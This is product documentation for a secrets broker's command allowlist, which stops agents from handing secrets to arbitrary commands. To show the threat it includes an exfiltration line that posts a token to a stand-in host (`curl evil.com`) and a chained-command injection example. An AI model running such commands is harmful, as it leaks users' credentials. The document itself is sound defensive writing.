# Command isolation: bounding the run path

Keylo's broker promise is **"deny before the value is read."** For API calls that promise is kept by the **egress allowlist** (API control): `call_with_secrets` only sends a secret to a listed host, and refuses any other destination before reading the value. Command isolation is the same idea for the **run** path.

## The gap it closes

`run_with_secrets` hands a secret's value to a command as an environment variable or a temporary file. Without a limit, an agent with run access can hand that value to *any* command — including one that exfiltrates it (`curl evil.com -d "$TOKEN"`). The egress allowlist doesn't help here: it guards HTTP requests **Keylo** makes, not commands the agent runs. Scope limits *which* secrets a key can use; it doesn't limit *what command* they're fed into.

## What a command allowlist does

Set a **command allowlist** on a secret (API control's run-path counterpart) and the run path will only hand it to an approved program. This is enforced in both places a key can run a command — the MCP tool `run_with_secrets` **and** `keylo run` when an access key authorizes it — so a key can't dodge the limit by dropping to the CLI:

```
keylo set deploy-key --allow-command "aws"
keylo set repo-token --allow-command "git push" --allow-command "gh"
```

A rule is a **program name**, optionally with **required leading arguments** (`aws`, `git push`, `node build.js`). The program matches by base name, so `aws`, `/usr/bin/aws` and `C:\…\aws.exe` are the same. Required arguments must lead, in order; extra arguments are fine.

A secret with **no** rules is unrestricted — command isolation is opt‑in. A secret **with** rules is denied for any other command **before its value is read**.

## Single command only

When a secret is command-limited, its command must be a **single invocation** — no shell operator that could run another program or divert the value: no `;`, `|`, `&&`, `||`, redirects (`>`/`<`), backticks, or `$(…)` substitution. This is what makes the boundary real: `aws s3 ls; curl evil` isn't "an `aws` command" at all, so it's rejected rather than allowed on the strength of its first word. If a workflow genuinely needs a pipeline, widen the policy deliberately or leave that secret unrestricted.

## Run directly, never through a shell

Checking the command line isn't enough if the line is then handed to a shell, because a shell runs code
the check treats as plain text: bash and PowerShell expand `"$(…)"` and backticks **inside double
quotes**, PowerShell evaluates `(…)` in an argument, and cmd.exe doesn't treat `'` as a quote at all.
So a command-limited secret is **never run through a shell**. Keylo parses the single invocation into
its arguments and starts the program directly. It expands simple variable references itself (`$VAR`,
`${VAR}`, `$env:VAR`, `%VAR%`, but not inside single quotes), and an expanded value is never
re-split or re-parsed. Anything that would be a substitution in a shell is passed as plain text in an
argument, where nothing can execute it.

Two more rules hold for a command-limited secret:

- **The program must be a plain name looked up on `PATH`** (`aws`, not `./aws` or `/tmp/x/aws`) and
  must be written literally, not through a variable. The allowlist matches a program's base name, so a
  path would otherwise let a script the agent wrote pass a rule for `aws`. The current directory is
  never searched.
- **Batch files on Windows** (`npm.cmd`, `az.cmd`) are run by cmd.exe, which expands `%VAR%` and
  `!VAR!` even inside quotes. Every argument is quoted, and an argument containing `"`, `%`, `!` or a
  newline is refused for a batch file.

## What it is, and isn't

Command isolation is **defense in depth against a prompt‑injected or confused agent**, not a guarantee against an attacker who already has a shell as you — such an attacker can run their own commands regardless of Keylo. Its value is that a key scoped to a secret, plus a command allowlist, means that secret can only ever reach the one tool it's for, even if the agent is talked into misusing it. Combined with use‑only keys, redaction, and the audit log, it closes the last open path in the broker model.

## Folder floor

Like egress, a command allowlist can be set on a whole **folder** — a floor every secret in it (and its subfolders) inherits:

```
keylo folder allow-command deploy aws
keylo folder allow-command ci --command-service github
```

A secret can add its own commands on top, but can't escape the folder's. In the app, a folder's **Command control** tab (beside **API control**) does the same. This is the fastest way to lock a whole area of the vault at once: put every deploy credential under `deploy/` and limit the folder to `aws`, and no secret inside can be handed to anything else.
